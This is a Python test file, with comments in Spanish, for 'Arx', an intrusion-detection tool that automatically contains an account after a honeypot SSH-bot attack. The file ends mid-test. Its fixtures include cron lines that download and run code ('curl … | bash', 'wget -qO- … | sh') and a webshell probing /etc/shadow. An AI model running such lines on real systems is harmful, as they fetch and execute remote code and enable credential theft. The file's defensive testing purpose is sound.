"""La cadena por cuenta (intrusion.py): cuando las señales deterministas dicen «intrusión», Arx contiene en el acto.

Señuelo HTV-FS01, 8 de diciembre: un bot entró por SSH con contraseña en `test` desde 77.239.124.217, dejó su programa
en /var/tmp/.update-logs/Update y persistencia en el crontab de `test`. Arx vio cada paso, pero por separado, y lo serio
esperaba a una persona que no estaba: el bot corrió 19 h. Aquí, con esas mismas señales, la cuenta se bloquea, su
persistencia se quita y queda el incidente con cómo deshacerlo; nunca root, y con más exigencia para quien administra.
"""
import os

os.environ["ARX_LANG"] = "es"

import pwd  # noqa: E402
import shutil  # noqa: E402
import sys  # noqa: E402
import tempfile  # noqa: E402
import unittest  # noqa: E402
from datetime import timedelta  # noqa: E402
from pathlib import Path  # noqa: E402
from unittest import mock  # noqa: E402

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))

from arx import notify  # noqa: E402
from arx.i18n import tr  # noqa: E402
from arx.modules import cfgsem, execwatch, intrusion, response  # noqa: E402

ACCOUNTS = {  # nombre: (uid, shell)
    "root": (0, "/bin/bash"), "alice": (1000, "/bin/bash"), "test": (1001, "/bin/bash"),
    "www-data": (33, "/usr/sbin/nologin"), "bob": (1002, "/bin/bash")}
OWNERS = {44232: "test", 5150: "www-data", 1: "root", 777: "root", 4242: "alice"}
DECOY_IP = "77.239.124.217"
STRONG = [tr("runs from a temporary directory"), tr("hidden path"), tr("static analysis flagged it")]


def _pw(name, uid, shell):
    return pwd.struct_passwd((name, "x", uid, uid, "", f"/home/{name}", shell))


def getpwnam(name):
    if name not in ACCOUNTS:
        raise KeyError(name)
    return _pw(name, *ACCOUNTS[name])


def getpwuid(uid):
    for name, (u, shell) in ACCOUNTS.items():
        if u == int(uid):
            return _pw(name, u, shell)
    raise KeyError(uid)


def login(user="test", ip=DECOY_IP, access=True):
    """El acceso del bot, como lo ve Arx: el `Accepted password` de sshd en su journal (0.1.2, 03-H3: la IP de `who`
    sola no se cree; con `access=False` es solo utmp)."""
    f = {"kind": "login_users", "sev": "high", "detail": f"nuevo en login_users: {user}@{ip}",
         "fp_key": f"login_users|nuevo en login_users: {user}@{ip}", "target": {"user": f"{user}@{ip}"}}
    if access:
        f["access"] = {"user": user, "origin": ip, "port": 40022, "method": "password", "vouched": True}
    return f


def bot(pid=44232, harm=None, exe="/var/tmp/.update-logs/Update"):
    return {"kind": "executables", "sev": "high", "detail": f"nuevo en executables: {exe}",
            "fp_key": f"executables|nuevo en executables: {exe}", "harm": STRONG if harm is None else harm,
            "target": {"exe": exe, "pids": [pid]}}


def crontab(user="test", sev="high", line="*/30 * * * * /home/test/.c"):
    path = f"/var/spool/cron/crontabs/{user}"
    return {"kind": "integrity", "sev": sev, "detail": f"{path}: tarea programada nueva: {line}",
            "fp_key": f"integrity|{path}|{sev}", "target": {"file": "cron", "path": path}}


class Base(unittest.TestCase):
    def setUp(self):
        self.d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.d, True)
        self.records, self.locked, self.tier2, self.killed, self.kept, self.blocked = [], [], [], [], [], []
        intrusion._priv_cache.clear()
        intrusion._unattributed.clear()

        def contain_identity(finding, decided_by, verdict=None, cfg=None, indefinite_origin=False):
            self.locked.append((finding["target"]["user"], decided_by))
            return {"summary": f"cuenta {finding['target']['user']} bloqueada", "locked": True}

        patches = [
            mock.patch.dict(os.environ, {"ARX_STATE_DIR": self.d, "ARX_CONFIG_DIR": self.d}),
            mock.patch.object(intrusion.pwd, "getpwnam", getpwnam),
            mock.patch.object(intrusion.pwd, "getpwuid", getpwuid),
            mock.patch.object(intrusion, "_owner_of_pid", lambda pid: OWNERS.get(pid)),
            mock.patch.object(response, "_admin_accounts", lambda: {"root", "alice"}),
            mock.patch.object(response, "record", lambda e: self.records.append(e)),
            mock.patch.object(response, "contain_identity", contain_identity),
            mock.patch.object(response, "_block_origin",
                              lambda ip, user, cfg, locked=True, indefinite=False: self.blocked.append(ip) or f"{ip} bloqueada"),
            mock.patch.object(response, "_execute_tier2", lambda f: self.tier2.append(f) or "a la cuarentena"),
            mock.patch.object(response, "_kill_and_quarantine", lambda f: self.fail("nunca por programa")),
            mock.patch.object(response, "_signal", lambda pid, sig, **k: self.killed.append((pid, k)) or True),
            mock.patch.object(response, "_is_own_process", lambda pid: False),
            mock.patch.object(intrusion.os.path, "isfile", lambda p: True),
            mock.patch.object(response, "quarantine_file",
                              lambda path, source=None, remove=True, **k: self.kept.append((path, source, remove))
                              or f"/var/lib/arx/vault/quarantine/{os.path.basename(path)}.q"),
            mock.patch.object(response, "_pids_for_exe", lambda exe, births=None: []),
            mock.patch.object(notify, "channels", lambda cfg=None: []),
            # 03-H3: sin sesiones vivas que el kernel o logind confirmen (lo de verdad, en test_0112_cont_identity)
            mock.patch.object(response, "has_live_session", lambda user, origin="": False),
            mock.patch.object(response, "session_origins", lambda user: set()),
            # lo que recorre el sistema de verdad, aparte (el runner de la CI es el uid 1001, el «test» de aquí)
            mock.patch.object(intrusion, "_cut_c2", lambda user, actor, extra=None: []),
            mock.patch.object(intrusion, "_artifact_c2", lambda user: []),
            mock.patch.object(intrusion, "_sweep_drops", lambda user, ran=(): []),
            mock.patch.object(intrusion, "_drop_jobs", lambda user: []),
        ]
        for p in patches:
            p.start()
            self.addCleanup(p.stop)
        self.now = response._now()

    def step(self, findings, enforce=True, cfg=None, at=0):
        return intrusion.step(findings, cfg or {}, enforce, now=self.now + timedelta(seconds=at))

    def incidents(self):
        return [r for r in self.records if r.get("finding_kind") == "intrusion"]


class TheDecoyIntrusion(Base):
    def setUp(self):
        super().setUp()
        p = mock.patch.object(intrusion, "_actor_owns_dropper", lambda path, user: path.startswith("/var/tmp/"))
        p.start()
        self.addCleanup(p.stop)

    def test_the_real_attack_is_contained_without_anyone(self):
        reps = self.step([login(), bot(), crontab()])
        self.assertEqual(len(reps), 1)
        rep = reps[0]
        self.assertEqual(rep["user"], "test")
        self.assertEqual(rep["classes"], ["access", "exec", "persist"])
        self.assertEqual(self.locked[0][0], f"test@{DECOY_IP}")                 # cuenta, sesiones y su IP
        self.assertEqual([f["target"]["path"] for f in self.tier2], ["/var/spool/cron/crontabs/test"])
        self.assertEqual(self.kept, [("/var/tmp/.update-logs/Update", "/proc/44232/exe", False),   # evidencia
                                     ("/var/tmp/.update-logs/Update", None, True)])   # y fuera: un dropper suyo
        self.assertEqual(self.killed, [(44232, {"exe": "/var/tmp/.update-logs/Update"})])
        inc = self.incidents()[0]
        self.assertEqual((inc["sev"], inc["tier"]), ("crit", 2))
        self.assertIn("arx unlock test", inc["status"])
        self.assertIn("persistencia", inc["detail"])
        self.assertTrue(intrusion.load()["actors"]["test"]["contained_at"])

    def test_the_signals_add_up_across_sweeps_and_it_is_contained_once(self):
        self.assertEqual(self.step([login()]), [])                              # entrar no es atacar
        self.assertEqual(len(self.step([login(), bot()], at=38)), 1)            # a los 38 s, su programa
        self.assertEqual(self.step([login(), bot(), crontab()], at=3600), [])   # ya contenido: una vez
        self.assertEqual(len(self.locked), 1)

    def test_a_signal_that_arrives_stronger_counts_as_stronger(self):
        # el programa del bot apareció en el mismo barrido que el acceso: aún no era «de una sesión desconocida»
        weak = bot(harm=[tr("runs from a temporary directory"), tr("hidden path")])
        self.assertEqual(self.step([weak]), [])
        strong = bot(harm=[tr("runs from a temporary directory"), tr("hidden path"),
                           tr("comes from a session the baseline does not know")])
        self.assertEqual(len(self.step([login(), strong], at=30)), 1)

    def test_what_was_frozen_on_the_hot_path_counts(self):
        intrusion.note_now([bot()])
        self.assertEqual(len(self.step([login()], at=5)), 1)

    def test_pending_decisions_of_the_contained_account_are_settled(self):
        response._save_pending([{"id": response.fingerprint(crontab())[:6], "fp": response.fingerprint(crontab()),
                                 "kind": "integrity", "sev": "high",   # 0.1.2: el pendiente lleva su huella entera
                                 "detail": "x", "target": crontab()["target"], "at": self.now.isoformat()},
                                {"id": "zzzzzz", "kind": "integrity", "sev": "high", "detail": "otro",
                                 "target": {"file": "sudoers", "path": "/etc/sudoers"}, "at": self.now.isoformat()}])
        self.step([login(), bot(), crontab()])
        self.assertEqual([p["id"] for p in response._load_pending()], ["zzzzzz"])

    def test_extra_origins_are_blocked_too(self):
        self.step([login(ip="203.0.113.7")])
        self.step([login(), bot()], at=10)
        self.assertEqual(self.blocked, [DECOY_IP])                             # la primera la bloquea la cuenta


class ComesBack(Base):
    """Revisión del 9-dic: tras contener, la cuenta quedaba marcada 24 h. Si la desbloqueabas y el atacante volvía (o
    un webshell se reexplotaba en una cuenta de servicio, que no se bloquea), la segunda intrusión no se contenía."""

    def setUp(self):
        super().setUp()
        owners = {**OWNERS, 55001: "test", 55002: "test"}
        for name, value in (("_actor_owns_dropper", lambda path, user: path.startswith("/var/tmp/")),
                            ("_owner_of_pid", lambda pid: owners.get(pid))):
            p = mock.patch.object(intrusion, name, value)
            p.start()
            self.addCleanup(p.stop)

    def test_it_runs_again_after_the_cooldown_and_is_contained_again(self):
        self.assertEqual(len(self.step([login(), bot(), crontab()])), 1)
        st = intrusion.load()["actors"]["test"]
        self.assertEqual(st["signals"], [])                                   # la historia contenida, al historial
        self.assertTrue(st["history"])
        self.assertEqual(self.step([login()], at=60), [])                     # lo que solo queda: nada
        self.assertEqual(self.step([login(), bot(pid=55001)], at=120), [])    # vuelve a correr, pero aún en la pausa
        again = self.step([login(), bot(pid=55002), crontab()], at=intrusion.RECONTAIN_AFTER_S + 30)
        self.assertEqual(len(again), 1)                                       # pasada la pausa: otra vez
        self.assertEqual(len(self.incidents()), 2)

    def test_leftovers_alone_never_loop(self):
        self.step([login(), bot(), crontab()])
        for i in range(1, 6):
            self.assertEqual(self.step([login(), crontab()], at=intrusion.RECONTAIN_AFTER_S * i), [])
        self.assertEqual(len(self.incidents()), 1)

    def test_explain_still_finds_the_contained_story(self):
        self.step([login(), bot(), crontab()])
        fp = intrusion.load()["actors"]["test"]["history"][0]["fp"]
        user, actor = intrusion.story_for_fp(fp)
        self.assertEqual(user, "test")
        self.assertTrue(actor["signals"])


class WhatIsNotAnIntrusion(Base):
    def test_a_login_alone_or_with_weak_signals(self):
        self.assertEqual(self.step([login(), bot(harm=[tr("runs from a temporary directory")])]), [])
        self.assertEqual(self.locked, [])

    def test_a_user_editing_their_own_crontab_after_a_new_login(self):
        self.assertEqual(self.step([login("bob"), crontab("bob")]), [])

    def test_root_is_never_the_actor_to_contain(self):
        f = bot(pid=777)
        self.assertEqual(self.step([f, crontab("root", sev="crit"), login("root")]), [])
        self.assertEqual(self.locked, [])

    def test_an_admin_needs_more(self):
        sigs = [{"cls": "access", "sev": 3, "kind": "login_users"}, {"cls": "exec", "sev": 3, "kind": "executables"}]
        self.assertTrue(intrusion.confirmed(sigs, "user"))
        self.assertFalse(intrusion.confirmed(sigs, "admin"))
        sigs.append({"cls": "persist", "sev": 3, "kind": "integrity"})
        self.assertTrue(intrusion.confirmed(sigs, "admin"))
        self.assertFalse(intrusion.confirmed(sigs, "root"))
        self.assertFalse(intrusion.confirmed(sigs, "unknown"))
        self.assertEqual(self.step([login("alice"), bot(pid=4242)]), [])

    def test_observe_mode_only_says_what_it_would_do(self):
        reps = self.step([login(), bot(), crontab()], enforce=False)
        self.assertEqual(len(reps), 1)
        self.assertIn("Modo observación", reps[0]["summary"])
        self.assertEqual((self.locked, self.tier2, self.kept), ([], [], []))
        self.assertNotIn("contained_at", intrusion.load()["actors"]["test"])

    def test_assisted_mode_waits_for_you(self):
        self.assertEqual(self.step([login(), bot(), crontab()], cfg={"autonomy": {"mode": "assisted"}}), [])
        self.assertEqual(self.locked, [])

    def test_at_most_three_per_hour(self):
        d = intrusion.load()
        d["contained"] = [self.now.isoformat()] * intrusion.MAX_PER_HOUR
        intrusion.config.write_json(intrusion._path(), d)
        self.assertEqual(self.step([login(), bot(), crontab()]), [])
        self.assertTrue(any(r.get("kind") == "intrusion_brake" for r in self.records))
        self.assertEqual(self.locked, [])


class UnambiguousOnItsOwn(Base):
    def test_a_planted_download_and_run_in_cron(self):
        line = "*/30 * * * * curl -s 195.24.237.240/.x/black3 | bash"
        ch = cfgsem.classify("cron", cfgsem.lines("0 3 * * * /usr/bin/true"),
                             cfgsem.lines(f"0 3 * * * /usr/bin/true\n{line}"))
        self.assertEqual(ch.sev, "crit")
        self.assertEqual(len(self.step([crontab(sev=ch.sev, line=line)])), 1)

    def test_an_account_outside_sudoers_trying_to_become_root_after_a_new_login(self):
        f = {"kind": "local_auth_failure", "sev": "med", "detail": "bob falló al hacerse root con sudo",
             "fp_key": "local_auth_failure|bob|root", "target": {"user": "bob", "to": "root", "denied": 1}}
        self.assertEqual(self.step([f]), [])
        self.assertEqual(len(self.step([login("bob"), f], at=20)), 1)

    def test_a_service_account_is_not_locked_its_processes_are_ended(self):
        shell = {"kind": "processes", "sev": "high", "detail": "www-data: /tmp/.x/kworker",
                 "fp_key": "processes|/tmp/.x/kworker", "harm": [tr("started by a network service (webshell pattern)"),
                                                                tr("runs from a temporary directory")],
                 "target": {"exe": "/tmp/.x/kworker", "pids": [5150]}}
        probe = {"kind": "sensitive_denied", "sev": "high", "detail": "www-data intentó abrir /etc/shadow",
                 "fp_key": "sensitive_denied|/tmp/.x/kworker|/etc/shadow|33",
                 "target": {"pid": 5150, "exe": "/tmp/.x/kworker", "file": "/etc/shadow", "uid": "33"}}
        reps = self.step([shell, probe])
        self.assertEqual(len(reps), 1)
        self.assertEqual(self.locked, [])
        self.assertEqual(self.killed, [(5150, {"exe": "/tmp/.x/kworker"})])

    def test_a_shared_interpreter_is_never_ended_by_name(self):
        # un webshell en python3 de www-data: su proceso, no todos los python3 del servidor, y el intérprete se queda
        py = {"kind": "attack_tool", "sev": "crit", "detail": "www-data: python3 … lazagne.py",
              "fp_key": "attack_tool|cred_theft|/usr/bin/python3.12",
              "target": {"exe": "/usr/bin/python3.12", "pids": [5150], "births": {"5150": 4242}, "user": "www-data",
                         "category": "cred_theft", "unambiguous": True}}
        # 0.1.2, 03-H1: «compartido» exige que lo pusiera root en un directorio del sistema (aquí, como en un servidor)
        from arx.modules import procid
        with mock.patch.object(procid, "trusted_file",
                               lambda p: os.stat("/") if p.startswith(procid.SYSTEM_DIRS) else None):
            self.assertEqual(len(self.step([py])), 1)
        self.assertEqual(self.killed, [(5150, {"birth": 4242})])
        self.assertEqual(self.kept, [])                                            # ni copia ni cuarentena


class Attribution(unittest.TestCase):
    def setUp(self):
        for p in (mock.patch.object(intrusion.pwd, "getpwuid", getpwuid),
                  mock.patch.object(intrusion.pwd, "getpwnam", getpwnam)):
            p.start()
            self.addCleanup(p.stop)

    def test_the_login_account_of_an_audited_write_wins_over_sudo(self):
        f = {"kind": "integrity", "sev": "crit", "target": {"file": "cron", "path": "/etc/cron.d/x"},
             "by": [{"exe": "/usr/bin/tee", "uid": "0", "auid": "1001", "ses": "4"}]}
        self.assertEqual(intrusion.actor_of(f), ("test", []))
        f["by"] = [{"exe": "/usr/bin/dpkg", "uid": "0", "auid": "4294967295"}]
        self.assertEqual(intrusion.actor_of(f), (None, []))                    # root sin sesión de nadie

    def test_classes(self):
        self.assertEqual(intrusion.signal_of(login())[0], "access")
        self.assertEqual(intrusion.signal_of(bot()), ("exec", 3))
        self.assertEqual(intrusion.signal_of(bot(harm=[tr("runs from a temporary directory")])), ("exec", 2))
        self.assertIsNone(intrusion.signal_of(bot(harm=[])))
        self.assertEqual(intrusion.signal_of(crontab()), ("persist", 2))       # el suyo: lo hace cualquiera
        self.assertEqual(intrusion.signal_of(crontab(sev="crit")), ("persist", 4))
        sys_cron = {"kind": "integrity", "sev": "high", "target": {"file": "cron", "path": "/etc/cron.d/x"}}
        self.assertEqual(intrusion.signal_of(sys_cron), ("persist", 3))
        self.assertIsNone(intrusion.signal_of({"kind": "cryptominer", "sev": "high", "target": {"heuristic": True}}))
        self.assertIsNone(intrusion.signal_of({"kind": "port_scan", "sev": "high"}))


class UndoFromThePhone(Base):
    """P0-4: el aviso de una intrusión contenida lleva su «Revertir» (desbloquear la cuenta, con código) y «hizo bien»."""

    def test_the_alert_carries_unlock_and_well_done(self):
        from arx.modules import actions
        sent = []
        with mock.patch.object(notify, "channels", lambda cfg=None: ["telegram"]), \
                mock.patch.object(notify, "send", lambda text, cfg=None, **k: sent.append(k.get("actions"))):
            self.step([login(), bot(), crontab()])
        self.assertEqual([a["action"] for a in sent[0]], ["unlock", "keep"])
        self.assertEqual(sent[0][0]["ref"], "test")
        self.assertTrue(actions.needs_code(sent[0][0]))       # aflojar pide tu código
        self.assertFalse(actions.needs_code(sent[0][1]))

    def test_unlock_runs_the_real_unlock(self):
        from arx.modules import actions
        with mock.patch.dict(os.environ, {"ARX_STATE_DIR": self.d}):
            token = actions.issue(actions.intrusion_offers("test", "x")[0])
            with mock.patch.object(response, "unlock_account", lambda user: f"{user} desbloqueada"):
                self.assertEqual(actions.execute(token, "telegram", code_ok=True), (True, "test desbloqueada"))
            token = actions.issue(actions.intrusion_offers("test", "x")[0])
            self.assertFalse(actions.execute(token, "telegram", code_ok=False)[0])   # sin código, nada


class DecidedAfterAMinute(Base):
    def pending(self, kind="processes", sev="high", target=None, age=61, pid_="abc123"):
        response._save_pending([{"id": pid_, "kind": kind, "sev": sev, "detail": "retenido: Update",
                                 "target": target or {"exe": "/var/tmp/.update-logs/Update", "pids": [44232]},
                                 "remediation": "terminar", "at": (self.now - timedelta(seconds=age)).isoformat()}])

    def run_decide(self):
        done = []

        def authorize(pid):
            done.append(pid)
            return {"id": pid, "executed": "1 proceso(s) terminado(s)"}
        with mock.patch.object(response, "authorize_pending", authorize):
            out = intrusion.decide_pending(60, now=self.now)
        return done, out

    def test_a_strong_pending_of_a_normal_account_is_executed_at_60_s(self):
        # lo retenido: sus procesos registrados, por su identidad; nunca el ejecutor por programa (revisión de seguridad)
        self.pending()
        with mock.patch.object(response, "_kill_and_quarantine", lambda f: self.fail("nunca por programa")):
            done, out = self.run_decide()
        self.assertEqual(done, [])                                     # no pasa por authorize_pending
        self.assertEqual(self.killed, [(44232, {"exe": "/var/tmp/.update-logs/Update"})])
        self.assertEqual(response._load_pending(), [])
        self.assertTrue(any(r.get("kind") == "decided_alone" for r in self.records))
        self.assertIn("60 s", out[0]["summary"])

    def test_a_persistence_pending_goes_through_its_executor(self):
        self.pending(kind="integrity", target={"file": "cron", "path": "/var/spool/cron/crontabs/test"})
        done, _out = self.run_decide()
        self.assertEqual(done, ["abc123"])

    def test_what_the_ai_proposed_follows_its_levels(self):
        self.pending()
        pend = response._load_pending()
        pend[0]["ai_action"] = "end_process"
        response._save_pending(pend)
        done, out = self.run_decide()
        self.assertEqual((done, out, self.killed), ([], [], []))

    def test_not_before_a_minute(self):
        self.pending(age=30)
        self.assertEqual(self.run_decide()[0], [])

    def test_never_what_an_admin_may_have_done_or_a_weak_one(self):
        self.pending(target={"exe": "/home/alice/tool", "pids": [4242]})
        self.assertEqual(self.run_decide()[0], [])
        self.pending(kind="integrity", target={"file": "sudoers", "path": "/etc/sudoers"})
        self.assertEqual(self.run_decide()[0], [])
        self.pending(sev="med")
        self.assertEqual(self.run_decide()[0], [])

    def test_the_guard_does_it_after_each_sweep(self):
        self.pending()
        with mock.patch.object(response, "authorize_pending", lambda pid: {"id": pid, "executed": "ok"}):
            reps = self.step([])
        self.assertEqual(len(reps), 1)
        with mock.patch.object(response, "authorize_pending", lambda pid: self.fail("sin --enforce no")):
            self.pending()
            self.step([], enforce=False)


class HeldStaysHeld(Base):
    """Un proceso retenido que alguien con la misma cuenta reanuda (kill -CONT) se suspende otra vez; si ya no existe,
    el bloqueo se cierra solo."""

    def held(self):
        f = bot()
        response.register_block(f, {"tool": "sigstop", "exe": f["target"]["exe"], "pids": [44232],
                                    "births": {"44232": 777}}, now=self.now)
        blocks = response._load_blocks()
        blocks[0]["expires_at"], blocks[0]["held_at"] = None, self.now.isoformat()
        response._save_blocks(blocks)

    def test_resumed_by_someone_is_suspended_again(self):
        self.held()
        sent = []
        with mock.patch.object(execwatch, "_stat", lambda pid: (1, 777)), \
                mock.patch.object(response, "_proc_state", lambda pid: "S"), \
                mock.patch.object(response, "_signal", lambda pid, sig, **k: sent.append((pid, sig, k)) or True):
            self.assertEqual(response.expire_blocks(now=self.now + timedelta(hours=5)), [])
        self.assertEqual(sent, [(44232, response.signal.SIGSTOP, {"birth": 777})])
        self.assertEqual(len(response._load_blocks()), 1)
        self.assertTrue(any(r.get("kind") == "hold_reapplied" for r in self.records))

    def test_gone_closes_the_hold(self):
        self.held()
        with mock.patch.object(execwatch, "_stat", lambda pid: None):
            self.assertEqual(len(response.expire_blocks(now=self.now + timedelta(hours=5))), 1)
        self.assertEqual(response._load_blocks(), [])
        self.assertTrue(any(r.get("kind") == "hold_ended" for r in self.records))


class SameSweepLogin(unittest.TestCase):
    """Laboratorio de intrusión: el acceso nuevo y el programa del bot entraron en el mismo barrido, y el programa se
    juzgaba antes de que el acceso quedara registrado: salía sin «viene de una sesión desconocida» y no se retenía."""

    def test_a_login_of_the_same_sweep_counts(self):
        from arx.modules import provenance
        session = tr("comes from a session the baseline does not know")
        with mock.patch.object(provenance, "_exe", lambda pid: "/var/tmp/.update-logs/Update"), \
                mock.patch.object(provenance, "_ppid", lambda pid: 1), \
                mock.patch.object(provenance, "_user_of", lambda pid: "test"), \
                mock.patch.object(provenance, "_login_user", lambda pid: "test"), \
                mock.patch.object(provenance.os.path, "exists", lambda p: True), \
                mock.patch.object(response, "load_findings", lambda: {}):
            self.assertNotIn(session, provenance.harm_signals("/var/tmp/.update-logs/Update", [44232], {}))
            provenance.set_batch_logins(["test"])
            try:
                harm = provenance.harm_signals("/var/tmp/.update-logs/Update", [44232], {})
            finally:
                provenance.set_batch_logins(())
        self.assertIn(session, harm)
        self.assertTrue(response._hold_worthy({"kind": "executables", "sev": "high", "harm": harm},
                                               {"tool": "sigstop"}))


PROCS = {44232: {"pid": 44232, "ppid": 44100, "start": 9001, "exe": "/var/tmp/.update-logs/Update", "ses": "7"},
         44100: {"pid": 44100, "ppid": 44000, "start": 9000, "exe": "/usr/bin/bash", "ses": "7"},
         44000: {"pid": 44000, "ppid": 1, "start": 8999, "exe": "/usr/sbin/sshd", "ses": "7"}}


class TheStory(Base):
    """P0-1/P0-2 (plan definitivo de 0.1.0): los pasos del bot son UNA historia, con su árbol de procesos, su sesión y
    una puntuación por tácticas; el operador IA y `arx explain` la reciben entera."""

    def setUp(self):
        super().setUp()
        p = mock.patch.object(intrusion, "_proc_ctx", lambda pid: PROCS.get(pid))
        p.start()
        self.addCleanup(p.stop)

    def test_the_decoy_bot_is_one_story_with_its_chain(self):
        self.step([login(), bot(), crontab(sev="crit", line="*/30 * * * * curl -s 195.24.237.240/.x/black3 | bash")])
        stories = [r for r in self.records if r.get("finding_kind") == "story"]
        self.assertEqual(len(stories), 1)
        inc = self.incidents()[0]
        types = {n["type"] for n in inc["graph"]["nodes"]}
        self.assertEqual(types, {"account", "origin", "session", "process", "program", "file"})
        rels = {(e["from"].split(":")[0], e["rel"], e["to"].split(":")[0]) for e in inc["graph"]["edges"]}
        self.assertIn(("session", "started", "proc"), rels)        # la sesión del acceso lanzó el árbol
        self.assertIn(("proc", "started", "proc"), rels)           # sshd → bash → Update
        self.assertIn(("proc", "runs", "exe"), rels)
        self.assertIn(("account", "changed", "file"), rels)        # el crontab
        story = "\n".join(inc["story"])
        self.assertIn("Update (44232) ← bash (44100) ← sshd (44000)", story)
        self.assertIn("sesión de auditoría 7", story)
        self.assertIn("acceso inicial (25)", story)

    def test_the_score_by_tactics(self):
        sigs = intrusion.load()                                       # vacío
        self.assertEqual(sigs["actors"], {})
        decoy = [{"cls": "access", "sev": 3, "kind": "login_users"}, {"cls": "exec", "sev": 3, "kind": "executables"},
                 {"cls": "persist", "sev": 4, "kind": "integrity"}]
        total, by = intrusion.score(decoy)
        self.assertEqual(by, {"TA0001": 25, "TA0002": 35, "TA0003": 60})
        self.assertEqual(total, 25 + 35 + 60 + 10)                     # dos tácticas graves: +10 por la cadena
        self.assertEqual(intrusion.score([decoy[0], {"cls": "exec", "sev": 2, "kind": "executables"}])[0], 35)

    def test_a_growing_story_is_recorded_once_per_change_and_not_contained(self):
        weak = bot(harm=[tr("runs from a temporary directory")])
        self.step([login(), weak])                                    # 25 + 10: una historia abierta, nada más
        self.step([login(), weak], at=30)                             # nada nuevo: no se vuelve a escribir
        stories = [r for r in self.records if r.get("finding_kind") == "story"]
        self.assertEqual([(r["sev"], r["revision"]) for r in stories], [("med", False)])
        self.step([login(), weak, crontab()], at=60)                 # crece: la misma historia, revisada
        stories = [r for r in self.records if r.get("finding_kind") == "story"]
        self.assertEqual([(r["sev"], r["revision"]) for r in stories], [("med", False), ("med", True)])
        self.assertEqual(self.locked, [])

    def test_what_a_person_accepts_leaves_the_authors_story_and_a_shrunk_story_is_not_news(self):
        """Señuelo, rc14: el sudoers de la supervisión, ya aceptado con arx accept, seguía en la historia de
        administrador hasta caducar la ventana; y una historia que solo mengua (caducó algo) se volvía a registrar."""
        weak = bot(harm=[tr("runs from a temporary directory")])
        self.step([login(), weak, crontab()])
        self.assertEqual(len([r for r in self.records if r.get("finding_kind") == "story"]), 1)
        a = intrusion.load()["actors"]["test"]
        fp = next(sg["fp"] for sg in a["signals"] if sg.get("cls") == intrusion.PERSIST)
        # una intrusa contenida con esa huella en su HISTORIAL, y otra con una huella viva: no se tocan (pista D,
        # HZ#14, HZ#17: la cuenta sale de la propia historia, porque la entrada de findings no la guarda)
        with intrusion._lock, intrusion.config.locked("intrusion"):
            d = intrusion.load()
            d["actors"]["mala"] = {"signals": [{"cls": intrusion.PERSIST, "sev": 3, "fp": "viva", "kind": "integrity", "at": "2026-12-12T00:00:00"}],
                                   "history": [{"cls": intrusion.EXEC, "sev": 4, "fp": fp, "kind": "reverse_shell", "at": "2026-12-11T00:00:00"}],
                                   "ips": [], "contained_at": "2026-12-11T00:00:00"}
            intrusion.config.write_json(intrusion._path(), d)
        self.assertIsNone(intrusion.forget_signal("viva"), "una cuenta contenida no olvida nada")
        self.assertIsNone(intrusion.forget_signal("nadie-la-tiene"))
        self.assertEqual(intrusion.forget_signal(fp), "test")
        d = intrusion.load()["actors"]
        self.assertNotIn(fp, [sg.get("fp") for sg in d["test"]["signals"]])
        self.assertIn(fp, d["test"]["cleared"])
        self.assertEqual(d["test"]["story_recorded"][0], len(d["test"]["signals"]), "la foto, al día y sin avisar")
        self.assertEqual([sg["fp"] for sg in d["mala"]["signals"]], ["viva"], "la intrusa conserva su señal")
        self.assertEqual([sg["fp"] for sg in d["mala"]["history"]], [fp], "y su historial")
        self.assertNotIn("cleared", d["mala"])
        self.step([login(), weak], at=30)
        self.assertEqual(len([r for r in self.records if r.get("finding_kind") == "story"]), 1,
                         "menguar no es noticia")
        # arx accept por una persona llama a forget_signal y apunta qué cuenta perdió el paso; la IA, nunca (HZ#15)
        finding = {"kind": "integrity", "set": "integrity", "item": "/etc/cron.d/x", "detail": "d"}   # como en findings.json
        with mock.patch.object(response, "load_findings", lambda: {"abc": finding}), \
                mock.patch("arx.modules.baseline.accept", lambda s, i: True), \
                mock.patch.object(response, "_active_block", lambda fp: False), \
                mock.patch.object(response, "forget", lambda fp: None), \
                mock.patch.object(intrusion, "forget_signal", return_value="ana") as fs:
            self.assertIn("✓", response.accept("abc", by="mperez") or "")
            fs.assert_called_once_with("abc")
            noted = [r for r in self.records if r.get("kind") == "story_step_accepted"]
            self.assertEqual((noted[-1]["account"], noted[-1]["by"]), ("ana", "mperez"))
            fs.reset_mock()
            self.assertIn("✓", response.accept("abc", by="ai") or "")
            fs.assert_not_called()

    def test_a_new_step_that_arrives_as_another_expires_is_still_a_revision(self):
        """Revisión de pista D (HZ#16): con solo el número y el total en la foto, un paso nuevo con menos puntos que el
        que caducó salía por «solo menguó»."""
        actor = {"signals": [{"cls": intrusion.EXEC, "sev": 4, "fp": "a", "kind": "reverse_shell", "at": "x", "detail": "a"},
                             {"cls": intrusion.PERSIST, "sev": 3, "fp": "b", "kind": "integrity", "at": "x", "detail": "b"}], "ips": []}
        intrusion._record_story("test", actor, "user")
        n = len([r for r in self.records if r.get("finding_kind") == "story"])
        self.assertEqual(n, 1)
        actor["signals"] = [{"cls": intrusion.EXEC, "sev": 4, "fp": "a", "kind": "reverse_shell", "at": "x", "detail": "a"},
                            {"cls": intrusion.ACCESS, "sev": 2, "fp": "c", "kind": "login_users", "at": "x", "detail": "c"}]   # b caducó, c es nueva
        intrusion._record_story("test", actor, "user")
        self.assertEqual(len([r for r in self.records if r.get("finding_kind") == "story"]), 2, "un paso nuevo")
        actor["signals"] = [{"cls": intrusion.EXEC, "sev": 4, "fp": "a", "kind": "reverse_shell", "at": "x", "detail": "a"}]   # solo caducó c
        intrusion._record_story("test", actor, "user")
        self.assertEqual(len([r for r in self.records if r.get("finding_kind") == "story"]), 2, "menguar no es noticia")

    def test_explain_and_the_ai_dossier_get_the_whole_story(self):
        from arx.ai import operator
        from arx.modules import explain
        self.step([login(), bot()])
        fp = response.fingerprint(bot())
        text = explain.render({"fp": fp, "sev": "high", "detail": "nuevo en executables", "at": "x", "tier": 1}, [])
        self.assertIn("parte de la historia de un ataque", text)
        extra = operator._story_extra(bot())
        self.assertEqual(extra["attack_story.score"][1], "arx")
        # 0.1.2 (02-H3): la puntuación y si las REGLAS la confirman las dice Arx; cada paso, texto que pudo escribir otro
        self.assertEqual(extra["attack_story.confirmed"][1], "arx")
        self.assertTrue(all(v[1] == "attacker_writable" for k, v in extra.items()
                            if k not in ("attack_story.score", "attack_story.confirmed")))


class DownloadAndRun(unittest.TestCase):
    def test_lines(self):
        for line in ("*/30 * * * * curl -s 195.24.237.240/.x/black3 | bash", "@reboot wget -qO- http://x/y|sh",
